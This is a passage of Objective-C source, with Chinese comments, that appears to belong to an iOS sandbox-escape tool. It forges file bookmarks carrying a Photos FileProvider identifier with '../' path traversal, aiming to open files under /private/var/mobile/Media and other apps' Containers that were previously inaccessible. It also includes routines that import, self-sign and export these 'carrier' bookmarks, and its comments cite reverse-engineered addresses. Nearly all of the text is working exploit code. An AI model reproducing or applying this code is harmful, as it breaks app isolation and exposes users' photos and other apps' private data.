    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 5, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}

NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!gProxy) hd_connect();
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) return @{ @"ok": @NO, @"error": @"no carrier" };

    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] &&
                      [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0);
    return result;
}

// 载体书签纯导出：把 FPCarrier 造好（并缓存）的载体书签原样 base64 出去。
// 只读缓存，不解析、不消费、不额外碰 daemon；调用方负责 free 返回串。
const char *hd_export_carrier_b64(void) {
    NSData *bm = nil;
    if (!FPCarrier(&bm, nil, nil) || bm.length == 0) return NULL;
    NSString *b64 = [bm base64EncodedStringWithOptions:0];
    if (b64.length == 0) return NULL;
    return strdup(b64.UTF8String);
}

// 自签载体（照参考探测 adoptSelfCarrier 的原样走法）：给自己的沙盒主目录
// （NSHomeDirectory，isDirectory:YES）用 bookmarkDataWithOptions:0 造书签。
// 参考探测真机实证：这个书签自带可用 0x2070 记录（blob + LocalStorage domain），
// 全程不经文件选择器、不经 daemon。
// 照参考探测 adoptSelfCarrier（0x100005180）的对齐点：书签造出来就原样装入
// （ivar + UserDefaults + 载体文件三路落盘它都做），0x2070 只影响日志不影响
// 成败——所以这里 fpid 解析失败也照样收，绝不因格式变化把自签路堵死。
NSDictionary *hd_adopt_self_carrier(void) {
    NSString *home = NSHomeDirectory();
    L(@"adopt_self_carrier -> %@", home);
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:home isDirectory:YES]
                  bookmarkDataWithOptions:0
                  includingResourceValuesForKeys:nil relativeToURL:nil error:&e];
    if (bm.length == 0)
        return @{ @"ok": @NO, @"error": [NSString stringWithFormat:@"书签造不出来：%@ %ld",
                  e.domain, (long)e.code] };
    NSData *rec = BMRecordForEither(bm, 0x2070);
    NSString *blob = @"", *dom = @"";
    BMExtractBlobDomain(rec, &blob, &dom);
    // 0x2070 里解析不出 blob 的书签（如自签主目录的 0x2070 是二进制）装进去
    // 只会占住最高优先候选、把能用的兜底链全堵死——不装、不落盘，让探测走
    // 后面的候选链（真机实证：免载体候选链 3/3 全通）。
    if (blob.length == 0)
        return @{ @"ok": @NO,
                  @"error": @"这本书签里没有可用的 FileProvider 身份（0x2070 解析不出 blob），不装入" };
    gImportedCarrierBM = [bm copy];
    gImportedCarrierBlob = blob;
    gImportedCarrierDomain = dom;
    NSString *path = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/ImportedCarrier.bookmark"];
    [bm writeToFile:path options:NSDataWritingAtomic error:NULL];
    L(@"carrier: self carrier adopted (%lu B, 0x2070 %@, blob %lu chars, domain %@)",
      (unsigned long)bm.length, rec ? @"present" : @"absent",
      (unsigned long)blob.length, dom);
    return @{ @"ok": @YES, @"blobChars": @(blob.length), @"domain": dom };
}

// 从文件/选择器导入真载体：字节原样吃进。照参考探测 storeCarrierBookmark:error:
// （0x100004f2c）的验收口径一比一：magic "book" + 0x2070 记录存在即收——
// 参考探测对 0x2070 只做存在性检查（0x100007774），fpid 的 blob/domain 解析
// 仅用于日志，绝不因 fpid 格式变化拒用户的文件夹。装入后落盘到
// Documents/ImportedCarrier.bookmark 供冷启动读回。
NSDictionary *hd_import_carrier(NSData *data) {
    L(@"import_carrier -> %lu bytes", (unsigned long)data.length);
    if (data.length < 0x10)
        return @{ @"ok": @NO, @"error": @"文件太小，不像载体书签" };
    // 照参考探测 0x1000073d4：magic "book"。
    uint32_t magic = 0;
    [data getBytes:&magic range:NSMakeRange(0, 4)];
    if (magic != 0x6b6f6f62)
        return @{ @"ok": @NO, @"error": @"不是书签文件（缺 book 头）" };
    NSData *rec = BMRecordForEither(data, 0x2070);
    if (!rec)
        return @{ @"ok": @NO, @"error": @"这个文件夹没有 FileProvider id（书签里没有 0x2070 记录）" };
    NSString *blob = @"", *dom = @"";
    BMExtractBlobDomain(rec, &blob, &dom);
    // 同自签载体：0x2070 在但解析不出 blob 的书签不装（会堵死兜底链）。
    if (blob.length == 0)
        return @{ @"ok": @NO,
                  @"error": @"这个文件夹没有可用的 FileProvider 身份（0x2070 解析不出 blob）" };
    gImportedCarrierBM = [data copy];
    gImportedCarrierBlob = blob;
    gImportedCarrierDomain = dom;
    NSString *path = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/ImportedCarrier.bookmark"];
    [data writeToFile:path options:NSDataWritingAtomic error:NULL];
    L(@"carrier: imported from file (%lu B, blob %lu chars, domain %@)",
      (unsigned long)data.length, (unsigned long)blob.length, dom);
    return @{ @"ok": @YES, @"blobChars": @(blob.length), @"domain": dom };
}


